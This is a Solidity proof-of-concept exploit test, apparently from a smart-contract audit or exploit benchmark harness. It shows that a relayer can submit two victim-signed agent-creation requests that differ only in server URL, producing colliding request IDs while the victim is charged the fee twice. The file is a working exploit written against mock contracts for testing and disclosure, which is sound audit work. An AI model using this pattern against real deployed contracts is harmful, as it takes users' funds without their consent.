// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L08_r1 is ExhibitHarness {
    uint256 private constant PK = 0xA11CE;
    address private constant RELAYER = address(0xBEEF);

    function _sign(bytes32 projectId, string memory proposal, string memory serverURL)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function _setup(address signer) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1);

        mockToken.mint(signer, 100);
        vm.prank(signer);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_specific_timing", 1);

        address signer = vm.addr(PK);
        address feeWallet = blueprint.feeCollectionWalletAddress();

        _victim(signer);
        _attacker(RELAYER);
        _protocol(address(blueprint));

        _setup(signer);

        bytes32 projectId = bytes32(uint256(1));
        string memory proposal = "proposal";
        string memory url1 = "https://one.example";
        string memory url2 = "https://two.example";

        bytes memory sig1 = _sign(projectId, proposal, url1);
        bytes memory sig2 = _sign(projectId, proposal, url2);

        vm.prank(RELAYER);
        bytes32 req1 = blueprint.createAgentWithTokenWithSig(
            projectId, proposal, address(0), url1, address(mockToken), sig1
        );

        bytes memory data2 = abi.encodeWithSignature(
            "createAgentWithTokenWithSig(bytes32,string,address,string,address,bytes)",
            projectId,
            proposal,
            address(0),
            url2,
            address(mockToken),
            sig2
        );

        vm.prank(RELAYER);
        (bool ok2, bytes memory ret2) = address(blueprint).call(data2);
        assertTrue(ok2, "second signed request should succeed");

        bytes32 req2 = abi.decode(ret2, (bytes32));
        assertEq(req1, req2, "request IDs collide");
        assertEq(mockToken.balanceOf(feeWallet), 2, "both fees collected");
    }
}
